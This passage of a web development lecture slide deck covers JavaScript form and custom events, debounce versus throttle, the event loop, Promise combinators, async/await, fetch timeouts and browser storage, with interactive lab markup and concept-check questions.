Listening to the form's submit event rather than the submit button's click event unifies mouse clicks and Enter-key submission while engaging native HTML5 Constraint Validation automatically. Constructing new FormData(event.currentTarget) reads all named inputs, multi-select values (getAll), and File uploads cleanly without brittle manual querySelector calls. For keyboard ergonomics, modern standards mandate semantic event.key values ('Escape', 'Enter', 'ArrowDown') over deprecated numeric keyCode values, alongside event.isComposing checks to respect IME text composition and pre-mounted aria-live regions for screen-reader toast announcements.
-->

---
<!-- header: '4.5 Events, Forms & Performance' -->

## 4.5 `new CustomEvent()` Decoupling + Debounce vs Throttle

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Decoupled Publish-Subscribe via `new CustomEvent()`

```javascript
// Publisher: announce semantic state changes without coupling to panels
function notifyChange(action, total) {
  document.dispatchEvent(new CustomEvent('sprint:change', {
    detail: { action, total },
    bubbles: true, // Explicit opt-in (defaults to false)
  }));
}

// Subscriber: independent widgets react via unidirectional flow
document.addEventListener('sprint:change', (e) => {
  appendLog(`${e.detail.action} (${e.detail.total} tasks)`);
});
```

- Unidirectional flow: `User Action` ➔ `Immutable State` ➔ `replaceChildren()` + `CustomEvent`.

</div>
<div class="card">

### Rate Limiting High-Frequency Events: **Debounce** vs **Throttle**

| Strategy | Firing Rule | Classic Frontend Use Case |
| :--- | :--- | :--- |
| **Debounce** | Resets timer on each event; fires **once after `ms` of quiet** | Search autocomplete API, window `resize` recalc |
| **Throttle** | Runs **at most once every `ms`** during continuous activity | `scroll` progress indicator, drag coordinates |

```javascript
// Closure-powered Debounce (fires 300ms after typing pauses)
function debounce(fn, ms = 300) {
  let timerId;
  return (...args) => {
    clearTimeout(timerId);
    timerId = setTimeout(() => fn(...args), ms);
  };
}
searchInput.addEventListener('input', debounce(fetchResults, 300));
```

</div>
</div>
<div class="callout">
⚡ <strong>Performance Payoff:</strong> Typing 10 characters rapidly without Debounce triggers 10 competing API calls and race conditions; a 300ms Debounce reduces that burst to <strong>1 clean request</strong>!
</div>
</div>

<!--
This slide pairs two essential architectural patterns for scalable vanilla JavaScript UIs. First, native CustomEvent implements Publish-Subscribe over EventTarget, packaging structured immutable payloads inside event.detail so state layers never tightly couple to sidebars, badges, or audit logs. Second, high-frequency browser events (input, scroll, mousemove, resize) can fire dozens of times per second; wrapping handlers in closure-based Debounce (wait for quiet before running the final action) or Throttle (cap execution frequency to a steady cadence) protects both backend APIs and 60 FPS rendering smoothness.
-->

---
<!-- header: '4.5 Events, Forms & Performance' -->

## Interactive Lab: <code>Debounce</code> vs <code>Throttle</code> Timing Simulator

<div class="web-lab-stage" id="ch04-debounce-lab">
<div class="web-lab-toolbar">
  <button type="button" class="web-lab-btn is-active" id="db-fire-btn">⚡ Rapid Click Event (Fire!)</button>
  <button type="button" class="web-lab-btn" id="db-burst-btn">🔥 Auto-Burst 8× (every 90ms)</button>
  <button type="button" class="web-lab-btn" id="db-reset-btn">↺ Reset Counters</button>
</div>
<div class="web-lab-grid-55">
<div class="web-lab-panel" style="gap:7px;">
  <h3>Three Live Execution Lanes</h3>
  <div style="font-size:12.5px;font-weight:700;color:#dc2626;">1. Raw Listener (Every event hits API!): <span id="db-cnt-raw">0 calls</span></div>
  <div class="el-queue-box" id="db-lane-raw" style="min-height:32px;"></div>
  <div style="font-size:12.5px;font-weight:700;color:#0284c7;">2. Throttle 400ms (Steady cadence, ideal for Scroll): <span id="db-cnt-thr">0 calls</span></div>
  <div class="el-queue-box" id="db-lane-thr" style="min-height:32px;"></div>
  <div style="font-size:12.5px;font-weight:700;color:#0f766e;">3. Debounce 500ms (Wait for pause, ideal for Search): <span id="db-cnt-deb">0 calls</span></div>
  <div class="el-queue-box" id="db-lane-deb" style="min-height:32px;"></div>
</div>
<div class="web-lab-panel">
  <h3>Timing Algorithms &amp; When to Pick Each</h3>
  <div class="web-lab-console" id="db-lab-console" style="min-height:112px;">// Click "🔥 Auto-Burst 8×" to compare lanes:
// Raw: 8 immediate API calls (bandwidth waste &amp; race bugs)
// Throttle(400ms): sampled evenly (~2 calls during burst)
// Debounce(500ms): resets timer on each key, fires 1 call after pause!</div>
  <div class="callout" style="font-size:13.5px;padding:8px 12px;margin-top:auto;">
    ⚡ <strong>Mental Model:</strong> <code>Debounce</code> = "wait until typing stops" (Search); <code>Throttle</code> = "run at most once every N ms" (Scroll/Resize).
  </div>
</div>
</div>
</div>

<!--
High-frequency DOM events such as input, scroll, and resize can trigger dozens of callbacks per second. This timing simulator lets students trigger manual rapid clicks or an automated 8-event burst (90ms apart) across three live lanes—demonstrating how Raw hits the API 8 times, Throttle(400ms) samples at a steady interval, and Debounce(500ms) resets its timer on every event until the user pauses cleanly.
-->

---
<!-- header: '4.5 Events, Forms & Performance' -->

## Concept Check Question (CCQ 5)

<div class="ccq-columns">
<div class="ccq-text">

A task list delegates clicks on `<ul id="list">` for buttons formatted as `<button data-action="del"><svg>...</svg></button>`, while a live search box must avoid hitting the API on every single keystroke. Which statement is **correct**?

- **A.** Clicking the `<svg>` sets `event.target` to `<svg>` and `event.currentTarget` to `<ul>`, requiring `closest('button[data-action]')`; search should use **Debounce**.
- **B.** Clicking the `<svg>` sets `event.target` to `<ul>` and `event.currentTarget` to `<svg>`, allowing direct `tagName` checks; search should use **Throttle**.
- **C.** Clicking the `<svg>` requires calling `stopPropagation()` inside `<svg>` to reach `<ul>`; search should call `preventDefault()` on `change`.
- **D.** Event delegation works only for static buttons present at page load; dynamically added `<button>` nodes still require per-button `onclick` handlers.

</div>
<div class="ccq-logo">
<div class="ccq-badge-card">
<div class="ccq-badge-icon">🎯</div>
<strong>CCQ 5</strong><br>
<code>target</code> vs <code>currentTarget</code><br>
<code>closest()</code> Delegation<br>
Debounce vs Throttle
</div>
</div>
</div>

<!--
This question evaluates two practical event-engineering skills together. When a user clicks an <svg> nested inside a button, event.target is the deepest clicked node (<svg>) while event.currentTarget at the delegated parent listener is <ul id="list">; therefore event.target.closest('button[data-action]') is essential to match the button reliably. Meanwhile, live search autocomplete should wait until the user pauses typing for a short window (e.g., 300ms) before querying the API once with the complete term—the defining behavior of Debounce rather than periodic Throttle. Correct answer: A.
-->

---
<!-- _class: lead -->
<!-- header: '4.6 Async, Event Loop, Fetch & Storage' -->

# 4.6 Async, Event Loop, Fetch & Storage
### Concurrency Model, Promises, Parallel `async`/`await`, Fetch & Security

> Master non-blocking Event Loop scheduling, parallel `async`/`await`, and timeout-guarded `fetch()` to keep UIs responsive and resilient.

<!--
Section 4.6 (Slides 42 through 50) presents a comprehensive treatment of browser asynchronous programming and client storage: why single-threaded UIs need non-blocking I/O, the Event Loop architecture distinguishing Microtasks from Macrotasks reinforced by an 8-step interactive visualizer, the Promise state machine and combinators, avoiding accidental sequential waterfalls in async/await, resilient fetch() engineering with response.ok and AbortSignal.timeout()/any(), and a security-focused comparison of localStorage, sessionStorage, Cookies, and IndexedDB, ending with CCQ 6.
-->

---
<!-- header: '4.6 Async, Event Loop, Fetch & Storage' -->

## 4.6 Why Async? Single-Threaded Main Thread, UI Freeze & Callback Hell

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Single-Threaded Main Thread & UI Freeze Risk

- **Why Single-Threaded?**: Concurrent multi-threaded DOM mutations would cause severe race conditions and lock contention.
- **60 FPS Frame Budget**: Only **~16.6 ms per frame** for JS execution + style + layout + paint.
- **Synchronous Blocking Hazard**: Running a 3-second synchronous network call or heavy loop on the main thread:
  - **Freezes** clicks, typing, scrolling, and animations completely!
- **Solution**: Offload network I/O and timers to browser Web APIs so the main thread stays immediately responsive.

</div>
<div class="card">

### Evolution: From "Callback Hell" to `async` / `await`

```javascript
// ❌ Legacy Callback Hell (pyramid of doom, fragmented error handling)
fetchUser(id, (err, user) => {
  if (err) return handleError(err);
  fetchTasks(user.id, (err2, tasks) => {
    if (err2) return handleError(err2);
    fetchTips(tasks[0].cat, (err3, tip) => {
      if (err3) return handleError(err3);
      render(user, tasks, tip);
    });
  });
});

// ✅ Modern async / await (linear clarity, unified try / catch)
const user = await fetchUser(id);
const tasks = await fetchTasks(user.id);
const tip = await fetchTips(tasks[0].cat);
render(user, tasks, tip);
```

</div>
</div>
<div class="callout">
⏱️ <strong>CPU-Bound Work Note:</strong> Async <code>Promise</code> / <code>fetch</code> prevents <strong>I/O wait blocking</strong>; for heavy CPU tasks (image decoding, large crypto), offload compute to a background <strong>Web Worker</strong> thread.
</div>
</div>

<!--
Because the browser main thread handles JavaScript execution, user input dispatch, and frame rendering cooperatively, blocking it for more than a few dozen milliseconds visibly freezes the interface and degrades Interaction to Next Paint (INP). Non-blocking asynchronous APIs release the Call Stack immediately while the browser host performs network or timer work off-thread. Early nested callbacks created deeply indented "Callback Hell" with fragile error propagation, motivating the standardization of composable Promises (ES2015) and structured async/await syntax (ES2017).
-->

---
<!-- header: '4.6 Async, Event Loop, Fetch & Storage' -->

## 4.6 Event Loop Architecture: Microtask vs Macrotask & Rendering Tick

<div class="card-deck">
<div class="two-columns-64">
<div class="card" style="padding:14px 16px;">

### Browser Event Loop Single-Turn Scheduling Cycle

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 600 222" width="100%" role="img" aria-label="Browser Event Loop cycle diagram: Call Stack drains, then entire Microtask Queue drains, then Render Tick may paint, then one Macrotask dequeues" style="max-height:226px;display:block;">
  <rect x="12" y="14" width="160" height="84" rx="9" fill="#f0fdfa" stroke="#0d9488" stroke-width="2"/>
  <text x="92" y="38" text-anchor="middle" font-size="13" font-weight="700" fill="#134e4a">1. Call Stack</text>
  <text x="92" y="60" text-anchor="middle" font-size="11.5" fill="#334155">Execute sync code</text>
  <text x="92" y="80" text-anchor="middle" font-size="11" fill="#0f766e">Run until stack is empty</text>

  <rect x="214" y="14" width="174" height="84" rx="9" fill="#f5f3ff" stroke="#7c3aed" stroke-width="2.2"/>
  <text x="301" y="38" text-anchor="middle" font-size="13" font-weight="700" fill="#5b21b6">2. Microtask Queue</text>
  <text x="301" y="59" text-anchor="middle" font-size="11" fill="#6d28d9">Promise.then / await</text>
  <text x="301" y="77" text-anchor="middle" font-size="11" font-weight="700" fill="#5b21b6">⚡ Drain ALL (Checkpoint)</text>

  <rect x="430" y="14" width="158" height="84" rx="9" fill="#eff6ff" stroke="#0284c7" stroke-width="2"/>
  <text x="509" y="38" text-anchor="middle" font-size="13" font-weight="700" fill="#0c4a6e">3. Render Tick</text>
  <text x="509" y="59" text-anchor="middle" font-size="11" fill="#0369a1">rAF ➔ Style ➔ Layout</text>
  <text x="509" y="77" text-anchor="middle" font-size="11" fill="#0369a1">➔ Paint (~16.6ms)</text>

  <rect x="190" y="136" width="222" height="72" rx="9" fill="#fffbeb" stroke="#d97706" stroke-width="2"/>
  <text x="301" y="159" text-anchor="middle" font-size="13" font-weight="700" fill="#92400e">4. Macrotask Queue (Task)</text>
  <text x="301" y="179" text-anchor="middle" font-size="11" fill="#78350f">setTimeout / UI Event / fetch cb</text>
  <text x="301" y="197" text-anchor="middle" font-size="11" font-weight="700" fill="#b45309">⏱️ Dequeue 1 task per turn</text>

  <g stroke="#334155" stroke-width="2.2" fill="none">
    <path d="M172 56 L210 56"/>
    <path d="M388 56 L426 56"/>
    <path d="M509 98 L509 172 L416 172"/>
    <path d="M190 172 L92 172 L92 102"/>
  </g>
  <polygon points="212,56 204,51 204,61" fill="#334155"/>
  <polygon points="428,56 420,51 420,61" fill="#334155"/>
  <polygon points="414,172 422,167 422,177" fill="#334155"/>
  <polygon points="92,100 87,108 97,108" fill="#334155"/>
</svg>
</div>

</div>
<div class="card">

### Queue Classification & Strict Priority

| Queue Tier | Representative APIs | Drain Policy |
| :--- | :--- | :--- |
| **Microtask** | `Promise.then/catch`, `await` resume, `queueMicrotask()`, `MutationObserver` | **Drain 100%** right after Call Stack empties |
| **Macrotask** | `setTimeout`, `setInterval`, clicks, network task callbacks | **1 task per loop turn** |

- **Essential Priority Order**: `Sync Code` ➔ `All Microtasks` ➔ `Optional Render` ➔ `Next 1 Macrotask`.
- ⚠️ Never create infinite recursive microtask chains—they starve rendering and lock up the tab!

</div>
</div>
<div class="callout">
💡 <strong>Why <code>setTimeout(fn, 0)</code> Is Never Instant:</strong> <code>0ms</code> specifies only the minimum delay before entering the Macrotask Queue—it still waits behind all synchronous code and every queued Microtask!
</div>
</div>

<!--
The HTML Living Standard Event Loop coordinates all browser execution deterministically. Each turn runs a single Macrotask to completion on the Call Stack; immediately when the stack empties, a Microtask Checkpoint exhausts the entire Microtask Queue (including any new microtasks queued during draining). Only after zero microtasks remain does the browser consider executing requestAnimationFrame and painting a new frame before dequeuing the next Macrotask. This strict checkpoint explains why settled Promise callbacks invariably outrun setTimeout(..., 0).
-->

---
<!-- header: '4.6 Async, Event Loop, Fetch & Storage' -->

## Interactive Lab: Event Loop Step-Through Visualizer

<div class="web-lab-stage" id="ch04-loop-lab">
<div class="web-lab-toolbar">
<button type="button" class="web-lab-btn is-active" data-el-action="step">▶ Next Step</button>
<button type="button" class="web-lab-btn" data-el-action="auto">⏩ Auto Play</button>
<button type="button" class="web-lab-btn" data-el-action="reset">↺ Reset</button>
<span class="web-lab-badge" data-el-step-badge>Step 0 / 8</span>
</div>
<div class="web-lab-grid-55">
<div class="web-lab-panel">
<h3>Code Step-Through (Why Output is <code>1 ➔ 4 ➔ 3 ➔ 2</code>?)</h3>
<div style="display:flex;flex-direction:column;gap:4px;background:#f8fafc;border:1px solid #cbd5e1;border-radius:8px;padding:8px;">
<div class="el-code-line" data-el-line="1">1  console.log('1: sync start');</div>
<div class="el-code-line" data-el-line="2">2  setTimeout(() =&gt; log('2: macrotask'), 0);</div>
<div class="el-code-line" data-el-line="3">3  Promise.resolve().then(() =&gt; log('3: microtask'));</div>
<div class="el-code-line" data-el-line="4">4  console.log('4: sync end');</div>
<div class="el-code-line" data-el-line="5" style="color:#64748b;">5  // Sync ends ➔ Drain Microtasks ➔ Run 1 Macrotask</div>
</div>
<div class="callout" data-el-explain style="font-size:14px;padding:10px 12px;margin-top:auto;">
Global script <code>main()</code> is ready. Click "▶ Next Step" to observe why the <code>Promise</code> microtask always runs before <code>setTimeout(..., 0)</code>!
</div>
</div>
<div class="web-lab-panel" style="gap:6px;">
<div style="font-size:13px;font-weight:700;color:#134e4a;">📚 Call Stack (Synchronous Execution)</div>
<div class="el-queue-box" data-el-stack><span class="el-chip">main()</span></div>
<div style="font-size:13px;font-weight:700;color:#6d28d9;">⚡ Microtask Queue (<code>Promise.then</code>, drained first)</div>
<div class="el-queue-box" data-el-micro><span style="font-size:12.5px;color:#94a3b8;">(empty)</span></div>
<div style="font-size:13px;font-weight:700;color:#b45309;">⏱️ Macrotask Queue (<code>setTimeout</code>, one per tick)</div>
<div class="el-queue-box" data-el-macro><span style="font-size:12.5px;color:#94a3b8;">(empty)</span></div>
<div style="font-size:13px;font-weight:700;color:#0f172a;">🖥️ Console Output</div>
<div class="web-lab-console" data-el-console style="min-height:68px;">// (no output yet)</div>
</div>
</div>
</div>

<!--
This 8-step state machine traces one full turn of the HTML Living Standard Event Loop to clarify why the output order is deterministically 1 ➔ 4 ➔ 3 ➔ 2 rather than source-line order. First, the initial script executes synchronously to completion on the Call Stack (printing 1 and 4), while scheduling the zero-delay timer callback into the Macrotask Queue and the settled Promise reaction into the Microtask Queue. Second, the moment the Call Stack empties, the runtime performs a Microtask Checkpoint that exhausts every pending microtask (printing 3), including any microtasks enqueued during draining. Only after the Microtask Queue is completely empty and the browser has had an opportunity to update rendering does the Event Loop dequeue the next single Macrotask (printing 2).
-->

---
<!-- header: '4.6 Async, Event Loop, Fetch & Storage' -->

## 4.6 `Promise` Lifecycle & Combinators (`all`, `allSettled`, `race`, `withResolvers`)

<div class="card-deck">
<div class="two-columns">
<div class="card" style="padding:14px 16px;">

### Irreversible `Promise` State Machine

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 460 144" width="100%" role="img" aria-label="Promise state machine diagram transitioning irreversibly from pending to fulfilled or rejected" style="max-height:146px;display:block;">
  <rect x="14" y="48" width="128" height="48" rx="9" fill="#fef3c7" stroke="#d97706" stroke-width="2"/>
  <text x="78" y="69" text-anchor="middle" font-size="13" font-weight="700" fill="#92400e">pending</text>
  <text x="78" y="86" text-anchor="middle" font-size="10.5" fill="#78350f">Initial unsettled state</text>

  <rect x="224" y="10" width="222" height="48" rx="9" fill="#f0fdfa" stroke="#0d9488" stroke-width="2"/>
  <text x="335" y="31" text-anchor="middle" font-size="13" font-weight="700" fill="#134e4a">fulfilled (value)</text>
  <text x="335" y="48" text-anchor="middle" font-size="10.5" fill="#0f766e">Runs .then(onFulfilled) ➔ .finally()</text>

  <rect x="224" y="84" width="222" height="48" rx="9" fill="#fef2f2" stroke="#dc2626" stroke-width="2"/>
  <text x="335" y="105" text-anchor="middle" font-size="13" font-weight="700" fill="#991b1b">rejected (reason)</text>
  <text x="335" y="122" text-anchor="middle" font-size="10.5" fill="#b91c1c">Runs .catch(onRejected) ➔ .finally()</text>

  <path d="M142 62 C178 62 184 34 220 34" stroke="#0d9488" stroke-width="2.2" fill="none"/>
  <polygon points="222,34 214,29 214,39" fill="#0d9488"/>
  <text x="180" y="34" text-anchor="middle" font-size="10.5" font-weight="700" fill="#0f766e">resolve</text>

  <path d="M142 82 C178 82 184 108 220 108" stroke="#dc2626" stroke-width="2.2" fill="none"/>
  <polygon points="222,108 214,103 214,113" fill="#dc2626"/>
  <text x="180" y="122" text-anchor="middle" font-size="10.5" font-weight="700" fill="#b91c1c">reject</text>
</svg>
</div>

- Once **settled** (`fulfilled` or `rejected`), state is immutable forever; `.then()` always returns a new `Promise`.
- **ES2024 `Promise.withResolvers()`**: Destructures `{ promise, resolve, reject }` cleanly without constructor closure nesting.

</div>
<div class="card">

### Four Concurrency Combinators Compared

| Combinator | Resolution Rule | Failure Behavior & Ideal Use |
| :--- | :--- | :--- |
| **`Promise.all(list)`** | **All fulfill** ➔ array of values | Rejects immediately on first failure (Fail-Fast): co-dependent data |
| **`Promise.allSettled(list)`** | **All settle** (pass or fail) | Never rejects; returns `{ status, value / reason }`: multi-widget dashboards |
| **`Promise.race(list)`** | **First to settle** (either way) | Timeout races or fastest-responder selection |
| **`Promise.any(list)`** | **First to fulfill** | Throws `AggregateError` only if all reject: redundant mirrors |

```javascript
// Dashboard resilience: one failing widget never crashes the whole page!
const results = await Promise.allSettled([fetchTasks(), fetchTips()]);
```

</div>
</div>
<div class="callout">
💡 <strong>Selection Rule:</strong> Use <code>Promise.all()</code> when every resource is strictly required; default to <code>Promise.allSettled()</code> whenever partial UI degradation is preferable to total page failure.
</div>
</div>

<!--
A Promise encapsulates an immutable asynchronous state machine transitioning at most once from pending to either fulfilled (with a value) or rejected (with a reason). Combinators orchestrate concurrent Promises cleanly: Promise.all() enforces fail-fast all-or-nothing semantics; ES2020 Promise.allSettled() collects individual outcome descriptors without aborting peers, making it ideal for fault-tolerant dashboards and batch imports; Promise.race() settles with whichever input completes first; ES2021 Promise.any() resolves on the first fulfillment; and ES2024 Promise.withResolvers() exposes external resolve and reject handles cleanly for event-to-Promise adapters.
-->

---
<!-- header: '4.6 Async, Event Loop, Fetch & Storage' -->

## 4.6 `async` / `await` Patterns: Sequential vs Parallel Execution

<div class="card-deck">
<div class="two-columns">
<div class="card">

### ⚠️ Classic Perf Trap: Accidental Sequential Waterfall

```javascript
// ❌ Accidental Waterfall: independent calls take 300 + 400 = 700ms!
async function loadDashboardSlow() {
  const tasks = await fetchJson('/api/tasks'); // Waits 300ms
  const stats = await fetchJson('/api/stats'); // Then waits 400ms
  return { tasks, stats };
}

// ✅ Parallel Dispatch: both run concurrently in max(300, 400) = 400ms!
async function loadDashboardFast() {
  const [tasks, stats] = await Promise.all([
    fetchJson('/api/tasks'),
    fetchJson('/api/stats'),
  ]);
  return { tasks, stats };
}
```

</div>
<div class="card">

### Core `async` / `await` Semantics & Loop Traps

1. **`async` Always Returns a `Promise`**: Even `return 42` wraps cleanly into `Promise.resolve(42)`.
2. **`await` Suspends Only Its Function**: The main thread stays free; statements after `await` resume as a **Microtask**.
3. **Loop Pitfall: `Array.forEach(async ...)` Does NOT Await!**
   - `forEach` ignores returned Promises, causing the outer function to finish prematurely.
   - **Sequential iteration**: use `for (const item of list) { await ... }`.
   - **Parallel fan-out**: use `await Promise.all(list.map((x) => fetchItem(x)))`.

</div>
</div>
<div class="callout">
🚀 <strong>Concurrency Golden Rule:</strong> Chain consecutive <code>await</code> statements only when step 2 depends on step 1's output (e.g., <code>user.id</code>); dispatch independent requests concurrently via <code>Promise.all()</code> or <code>Promise.allSettled()</code>!
</div>
</div>

<!--
While async/await makes asynchronous control flow read cleanly with standard try/catch blocks, two common mistakes degrade performance or correctness. First, awaiting independent network requests sequentially creates an accidental waterfall where latencies sum instead of overlapping; wrapping independent Promises in Promise.all() runs them concurrently. Second, passing an async callback into Array.prototype.forEach() fails silently because forEach discards returned Promises; engineers must explicitly choose between sequential for...of loops and parallel Promise.all(list.map(...)) fan-outs.
-->

---
<!-- header: '4.6 Async, Event Loop, Fetch & Storage' -->

## Interactive Lab + Timeline: <code>Promise</code> Combinators Race Simulator

<div class="web-lab-stage" id="ch04-async-lab">
<div class="web-lab-toolbar">
  <button type="button" class="web-lab-btn is-active" data-async-mode="all">Promise.all()</button>
  <button type="button" class="web-lab-btn" data-async-mode="allSettled">Promise.allSettled()</button>
  <button type="button" class="web-lab-btn" data-async-mode="race">Promise.race()</button>
  <button type="button" class="web-lab-btn" data-async-mode="any">Promise.any()</button>
  <button type="button" class="web-lab-btn" id="async-fail-toggle">✅ API #2 Healthy (200 OK)</button>
</div>
<div class="web-lab-grid-46">
<div class="web-lab-panel">
  <h3>⏱️ Sequential Waterfall vs Parallel Gantt</h3>
  <div class="web-svg-box" style="padding:6px;">
  <svg viewBox="0 0 420 152" width="100%" role="img" aria-label="Sequential vs Parallel Fetch Timeline" style="max-height:155px;display:block;">
    <text x="10" y="18" font-size="11.5" font-weight="700" fill="#991b1b">❌ Sequential await (~950ms sum):</text>
    <rect x="10" y="26" width="120" height="22" rx="4" fill="#fee2e2" stroke="#dc2626"/>
    <text x="70" y="41" text-anchor="middle" font-size="10.5" font-weight="700" fill="#991b1b">API #1 (300ms)</text>
    <rect x="134" y="26" width="160" height="22" rx="4" fill="#fecaca" stroke="#dc2626"/>
    <text x="214" y="41" text-anchor="middle" font-size="10.5" font-weight="700" fill="#7f1d1d">API #2 (400ms)</text>
    <rect x="298" y="26" width="110" height="22" rx="4" fill="#fef3c7" stroke="#d97706"/>
    <text x="353" y="41" text-anchor="middle" font-size="10.5" font-weight="700" fill="#92400e">API #3 (250ms)</text>
    <text x="10" y="78" font-size="11.5" font-weight="700" fill="#0f766e">✅ Parallel Dispatch (max = 400ms):</text>
    <rect x="10" y="86" width="120" height="18" rx="4" fill="#ccfbf1" stroke="#0d9488"/>
    <text x="70" y="99" text-anchor="middle" font-size="10" font-weight="700" fill="#134e4a">API #1 · 300ms</text>
    <rect x="10" y="108" width="160" height="18" rx="4" fill="#99f6e4" stroke="#0f766e"/>
    <text x="90" y="121" text-anchor="middle" font-size="10" font-weight="700" fill="#134e4a">API #2 · 400ms</text>
    <rect x="10" y="130" width="100" height="18" rx="4" fill="#e0f2fe" stroke="#0284c7"/>
    <text x="60" y="143" text-anchor="middle" font-size="10" font-weight="700" fill="#0c4a6e">API #3 · 250ms</text>
    <line x1="170" y1="82" x2="170" y2="150" stroke="#0f766e" stroke-width="1.5" stroke-dasharray="3,2"/>
    <text x="178" y="120" font-size="11" font-weight="700" fill="#0f766e">400ms Done!</text>
  </svg>
  </div>
</div>
<div class="web-lab-panel">
  <h3>Combinator Verdict Simulator (Toggle Fault Injection Above)</h3>
  <div style="display:flex;gap:8px;flex-wrap:wrap;">
    <span class="web-lab-badge" id="async-status-badge">✅ Fulfilled</span>
    <span class="web-lab-badge is-warn" id="async-time-badge">Total Time: 400ms</span>
  </div>
  <div class="web-lab-console" id="async-lab-console" style="min-height:112px;"></div>
  <div class="callout" id="async-lab-explain" style="font-size:13.5px;padding:7px 11px;margin-top:auto;"></div>
</div>
</div>
</div>

<!--
Combining a visual Gantt timeline with an interactive Promise combinator simulator, this slide contrasts sequential waterfall awaiting against concurrent Promise fan-outs. By toggling a simulated 500 error on API #2 (400ms), students immediately observe Promise.all()'s fail-fast rejection, Promise.allSettled()'s fault-tolerant partial degradation, Promise.race()'s fastest settlement, and Promise.any()'s fastest-success resolution at 250ms.
-->

---
<!-- header: '4.6 Async, Event Loop, Fetch & Storage' -->

## 4.6 Modern `fetch()` Engineering: `res.ok`, `AbortSignal.timeout()` & Cancel

<div class="card-deck">
<div class="two-columns-64">
<div class="card">

### Production-Grade Async Fetch Pattern (Two-Step + Timeout + Cancel)

```javascript
async function fetchTaskTip(url, userSignal) {
  // Composite signal: user cancel OR 5s deadline, whichever fires first
  const signal = userSignal
    ? AbortSignal.any([userSignal, AbortSignal.timeout(5000)])
    : AbortSignal.timeout(5000);

  try {
    const res = await fetch(url, { signal });
    // ⚠️ fetch() does NOT reject on HTTP 404/500 — check res.ok!
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    return await res.json(); // Step 2: parse JSON body stream
  } catch (err) {
    if (err instanceof DOMException && err.name === 'TimeoutError') {
      throw new Error('Remote API timed out (5s)', { cause: err });
    }
    throw err;
  }
}
```

</div>
<div class="card">

### Four Non-Negotiable `fetch()` Rules

1. **Two-Step `await`**: First `await fetch()` resolves once response headers arrive; second `await res.json()` consumes the body stream.
2. **Always Check `if (!res.ok)`**: `fetch()` rejects only on network drop, DNS failure, CORS block, or abort—HTTP `404`/`500` resolve normally!
3. **`AbortSignal.timeout(5000)`**: Throws `DOMException` with `err.name === 'TimeoutError'` (distinct from manual cancel `'AbortError'`).
4. **Sending JSON**: Specify `method: 'POST'`, `headers: { 'Content-Type': 'application/json' }`, and `body: JSON.stringify(data)`.

</div>
</div>
<div class="callout">
🛡️ <strong>Prevent Stale Race Conditions:</strong> On rapid tab switches or live search edits, abort the previous in-flight <code>fetch()</code> via <code>AbortController</code> so a slow earlier response never overwrites newer UI state!
</div>
</div>

<!--
The modern Fetch API separates response-header arrival from body streaming, requiring two awaits (await fetch() followed by await res.json()). Production code must enforce four safeguards: explicitly checking res.ok because HTTP 4xx and 5xx statuses resolve rather than reject; enforcing declarative deadlines via AbortSignal.timeout(ms); combining user-triggered cancellation with timeouts using AbortSignal.any(); and preserving original failure stacks via ES2022 { cause: err }. Aborting superseded requests also eliminates UI race conditions where stale network responses arrive out of order.
-->

---
<!-- header: '4.6 Async, Event Loop, Fetch & Storage' -->

## 4.6 Browser Client Storage Comparison & Security Boundaries

<div class="card-deck">
<div class="two-columns-64">
<div class="card">

### Four Client-Side Storage Mechanisms Compared

| Mechanism | Capacity | Lifetime | Auto-Sent on HTTP? | Best Use Case & Characteristics |
| :--- | :---: | :--- | :---: | :--- |
| **`localStorage`** | ~5 MB | Persistent (same-origin) | No | UI preferences, offline drafts (sync string KV) |
| **`sessionStorage`** | ~5 MB | Cleared on tab close | No | Single-tab multi-step form drafts |
| **Cookies** | ~4 KB | `Expires` / `Max-Age` | **Yes** (every req) | Auth sessions (**`HttpOnly; Secure; SameSite`**) |
| **`IndexedDB`** | 100s MB+ | Persistent (quota-managed) | No | Async structured objects, Blobs, offline PWAs |

</div>
<div class="card">

### Defensive `localStorage` Read Pattern

```javascript
const KEY = 'web-lab04-sprint-v1';

function loadTasks(seed) {
  try {
    const raw = localStorage.getItem(KEY);
    if (!raw) return structuredClone(seed);
    const data = JSON.parse(raw);
    return Array.isArray(data) ? data : structuredClone(seed);
  } catch {
    // Guard against corrupted JSON, quota full, or blocked storage
    return structuredClone(seed);
  }
}
```

</div>
</div>
<div class="callout callout-warn">
🚨 <strong>Critical Security Rule:</strong> Any script on the same origin (including an injected XSS payload or compromised dependency) can read <code>localStorage</code> and <code>sessionStorage</code>! <strong>NEVER carelessly store sensitive auth tokens, passwords, or PII in <code>localStorage</code></strong>—manage session credentials via backend <code>HttpOnly; Secure; SameSite</code> cookies.
</div>
</div>

<!--
Browsers offer four distinct client storage engines with markedly different performance and security profiles. Synchronous Web Storage (localStorage and sessionStorage) stores UTF-16 strings up to roughly 5 MB per origin and must always be wrapped in try/catch with schema validation to survive private-browsing restrictions, QuotaExceededError, or corrupted JSON. Large structured datasets and binary offline caches belong in asynchronous IndexedDB. Crucially, because Web Storage is completely readable by JavaScript, any DOM XSS flaw immediately exposes everything stored inside; sensitive session tokens must instead be issued by the server inside HttpOnly, Secure, SameSite cookies inaccessible to document.cookie and client scripts.
-->

---
<!-- header: '4.6 Async, Event Loop, Fetch & Storage' -->

## Concept Check Question (CCQ 6)

<div class="ccq-columns">
<div class="ccq-text">

Inspect the async and `fetch()` code below (assume `/api/404` responds in 50ms with HTTP 404 Not Found). Which statement accurately describes its execution order and behavior?

```javascript
console.log('A');
setTimeout(() => console.log('B'), 0);
Promise.resolve().then(() => console.log('C'));
console.log('D');
// Also assume:
fetch('/api/404')
  .then(() => console.log('OK'))
  .catch(() => console.log('ERR'));
```

- **A.** First four lines log `A B C D`, and `fetch('/api/404')` rejects into `.catch()` logging `'ERR'`.
- **B.** First four lines log `A D B C`, and `fetch('/api/404')` rejects into `.catch()` logging `'ERR'`.
- **C.** First four lines log `A D C B`, and `fetch('/api/404')` automatically throws `TimeoutError` into `.catch()`.
- **D.** First four lines log `A D C B`, and `fetch('/api/404')` enters `.then()` logging `'OK'` because `fetch()` does not reject HTTP 404.

</div>
<div class="ccq-logo">
<div class="ccq-badge-card">
<div class="ccq-badge-icon">⚡</div>
<strong>CCQ 6</strong><br>
Event Loop Order<br>
<code>fetch()</code> 404 Trap<br>
Microtask Priority
</div>
</div>
</div>

<!--
